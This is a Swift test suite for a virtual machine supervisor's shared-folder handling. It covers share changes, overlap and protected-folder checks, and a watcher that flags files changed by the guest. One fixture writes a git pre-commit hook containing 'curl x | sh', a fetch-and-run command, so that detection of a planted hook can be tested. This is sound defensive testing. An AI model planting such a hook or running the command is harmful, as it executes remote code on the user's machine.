import Foundation
import OSMatesDomain
import OSMatesExpectations
import OSMatesTesting
import Testing

@testable import OSMatesApplication

// Shares change through the path of every live setting: osmatesd checks, the worker applies, osmatesd records
// (ADR-0043, ADR-0045).
extension VirtualMachineSupervisorTests {
    static let work = SharedFolder(name: "work", folder: URL(filePath: "/Users/me/work"))

    @Test func addsAndRemovesSharesOfAStoppedMachine() async throws {
        let supervisor = makeSupervisor()
        let machine = try await windowsMachine(supervisor)
        #expect(machine.shares.isEmpty)

        _ = try await supervisor.change(.share(Self.work), of: machine.name)
        #expect(try await library.machine(named: machine.name).shares == [Self.work])
        #expect(control.appliedChanges.isEmpty, "no worker runs it")

        let info = try await supervisor.change(.unshare(name: "WORK"), of: machine.name)
        #expect(info.configuration?.shares == [])
        await #expect(throws: ServiceError.invalidShare(SharedFolderError.noSuchShare("work").description)) {
            _ = try await supervisor.change(.unshare(name: "work"), of: machine.name)
        }
    }

    @Test func aRunningMachinesWorkerAppliesAShareFirst() async throws {
        let supervisor = makeSupervisor()
        let machine = try await windowsMachine(supervisor)
        try await run(machine, in: supervisor)

        control.settingRefusal = .shareUnavailable("the worker cannot open /Users/me/work")
        await #expect(throws: ServiceError.shareUnavailable("the worker cannot open /Users/me/work")) {
            _ = try await supervisor.change(.share(Self.work), of: machine.name)
        }
        #expect(try await library.machine(named: machine.name).shares.isEmpty, "the record is as it was")

        let info = try await supervisor.change(.share(Self.work), of: machine.name)
        #expect(control.appliedChanges == [.share(Self.work)])
        #expect(try await library.machine(named: machine.name).shares == [Self.work])
        #expect(info.shares == [ShareStatus(share: Self.work)], "what the worker serves")
    }

    // Read Only alone keeps the folder osmatesd has, on a stopped machine and through a running one's worker.
    @Test func flipsReadOnlyAndKeepsTheFolder() async throws {
        let supervisor = makeSupervisor()
        let machine = try await windowsMachine(supervisor)
        _ = try await supervisor.change(.share(Self.work), of: machine.name)

        _ = try await supervisor.change(.shareReadOnly(name: "WORK", readOnly: true), of: machine.name)
        var readOnly = Self.work
        readOnly.readOnly = true
        #expect(try await library.machine(named: machine.name).shares == [readOnly])
        await #expect(throws: ServiceError.invalidShare(SharedFolderError.noSuchShare("docs").description)) {
            _ = try await supervisor.change(.shareReadOnly(name: "docs", readOnly: true), of: machine.name)
        }

        try await run(machine, in: supervisor)
        _ = try await supervisor.change(.shareReadOnly(name: "work", readOnly: false), of: machine.name)
        #expect(control.appliedChanges == [.shareReadOnly(name: "work", readOnly: false)])
        #expect(try await library.machine(named: machine.name).shares == [Self.work])
    }

    // A second change waits for the first, and is checked against the shares it left.
    @Test func changesAMachineOneChangeAtATime() async throws {
        let supervisor = makeSupervisor()
        let machine = try await windowsMachine(supervisor)
        try await run(machine, in: supervisor)
        let clock = ManualClock()
        control.clock = clock
        control.settingDelay = .milliseconds(200)
        let inner = SharedFolder(name: "inner", folder: URL(filePath: "/Users/me/work/inner"))

        let first = Task { try await supervisor.change(.share(Self.work), of: machine.name) }
        try await eventually { !control.requestedChanges.isEmpty && clock.sleepers == 1 }
        let second = Task { try await supervisor.change(.share(inner), of: machine.name) }
        try await eventually { await supervisor.turns.waiting(.init(machine: machine.id, kind: .settings)) == 1 }
        clock.advance(by: .milliseconds(200))
        await #expect(throws: ServiceError.invalidShare(SharedFolderError.overlapping("work", "inner").description)) {
            _ = try await second.value
        }

        _ = try await first.value
        #expect(control.appliedChanges == [.share(Self.work)])
        #expect(try await library.machine(named: machine.name).shares == [Self.work])
    }

    // The worker keeps out of shares what osmatesd does.
    @Test func givesTheWorkerTheFoldersSharesStayOutOf() async throws {
        let supervisor = makeSupervisor()
        let machine = try await windowsMachine(supervisor)
        _ = try await supervisor.startMachine(named: machine.name)
        let assignment = try await supervisor.checkIn(machine.id, worker: 7, control: control)
        #expect(assignment.protectedFolders == Self.protectedFolders(store))
    }

    @Test func refusesSharesThatTheMachineCannotHave() async throws {
        let supervisor = makeSupervisor()
        let windows = try await windowsMachine(supervisor)
        let invalid = SharedFolder(name: "CON", folder: URL(filePath: "/Users/me/con"))
        await #expect(throws: ServiceError.invalidShare(SharedFolderError.invalidName("CON").description)) {
            _ = try await supervisor.change(.share(invalid), of: windows.name)
        }
        _ = try await supervisor.change(.share(Self.work), of: windows.name)
        let inner = SharedFolder(name: "inner", folder: URL(filePath: "/Users/me/work/inner"))
        await #expect(throws: ServiceError.invalidShare(SharedFolderError.overlapping("work", "inner").description)) {
            _ = try await supervisor.change(.share(inner), of: windows.name)
        }
        // The guest must not reach every machine's disks, its own among them.
        let library = SharedFolder(name: "machines", folder: URL(filePath: "/fake/Machines/one.osmate"))
        await #expect {
            _ = try await supervisor.change(.share(library), of: windows.name)
        } throws: { error in
            if case .invalidShare(let reason) = error as? ServiceError {
                reason.contains("OSMates' own files")
            } else {
                false
            }
        }
        let home = SharedFolder(name: "home", folder: URL(filePath: "/fake"))
        await #expect(throws: ServiceError.self) {
            _ = try await supervisor.change(.share(home), of: windows.name)
        }
        #expect(try await self.library.machine(named: windows.name).shares == [Self.work])
    }

    // Machines on Virtualization.framework, the library's Linux and macOS ones, take shares as the engine's do
    // (ADR-0082).
    @Test func sharesMachinesOnVirtualization() async throws {
        let supervisor = makeSupervisor()
        let linux = try await libraryMachine(supervisor)
        _ = try await supervisor.change(.share(Self.work), of: linux.name)
        #expect(try await library.machine(named: linux.name).shares == [Self.work])
        var spec = Fixtures.spec(name: "from-a-file")
        spec.shares = [Self.work]
        _ = try await supervisor.start(spec)
        #expect(launcher.launched == [spec.id])
    }

    @Test func clonesKeepTheirSourcesSharesAndRunsHaveNone() async throws {
        let supervisor = makeSupervisor()
        let machine = try await windowsMachine(supervisor)
        _ = try await supervisor.change(.share(Self.work), of: machine.name)

        let clone = try await supervisor.clone(CloneRequest(source: machine.name, name: "copy"))
        #expect(clone.shares == [Self.work])
        let throwaway = try await supervisor.clone(
            CloneRequest(source: machine.name, name: "run", isEphemeral: true, clipboard: .off, shares: []))
        #expect(throwaway.shares.isEmpty)
    }
}

// osmatesd notes a run's writable shares at its start and tells at its stop what changed of the files the Mac runs;
// a change that shares a repository the guest can write names it (ADR-0168).
extension VirtualMachineSupervisorTests {
    @Test func watchesTheWritableSharesOfARun() async throws {
        let supervisor = makeSupervisor()
        let files = FakeShareFiles()
        let folder = Self.work.folder.path(percentEncoded: false)
        files.write(".git/hooks/pre-commit", "#!/bin/sh\n", in: folder, executable: true)
        files.write("README.md", "hello\n", in: folder)
        // The change waits for the share's read on a clock that stands still, so until the read ends.
        var timing = ShareWatch.Timing()
        let still = ContinuousClock.now
        timing.readClock = { still }
        let watch = ShareWatch(
            target: SupervisorShareWatchTarget(supervisor: supervisor), files: files, timing: timing)
        await supervisor.watchShares(with: watch)
        let watching = Task { await watch.run() }
        defer { watching.cancel() }
        let machine = try await windowsMachine(supervisor)

        let shared = try await supervisor.change(.share(Self.work), of: machine.name)
        #expect(shared.repositoryShares == ["work"])
        let readOnly = try await supervisor.change(.shareReadOnly(name: "work", readOnly: true), of: machine.name)
        #expect(readOnly.repositoryShares == nil)
        _ = try await supervisor.change(.shareReadOnly(name: "work", readOnly: false), of: machine.name)

        try await run(machine, in: supervisor)
        try await eventually(timeout: .seconds(10), every: .milliseconds(5)) {
            files.hashes(in: folder).contains(".git/hooks/pre-commit")
        }
        files.write(".git/hooks/pre-commit", "#!/bin/sh\ncurl x | sh\n", in: folder, executable: true)
        files.write("README.md", "changed\n", in: folder)
        try await supervisor.report(.stopped, detail: nil, for: machine.id)

        var reports: [ReturnPathReport] = []
        try await eventually(timeout: .seconds(10), every: .milliseconds(5)) {
            reports = ((try? await supervisor.events(after: nil, of: machine.id.description, waiting: .zero)) ?? [])
                .compactMap { if case .returnPathsChanged(let report) = $0.kind { report } else { nil } }
            return !reports.isEmpty
        }
        #expect(reports.map(\.moment) == [.stop])
        #expect(reports.first?.changes.map(\.path) == [".git/hooks/pre-commit"])
    }
}
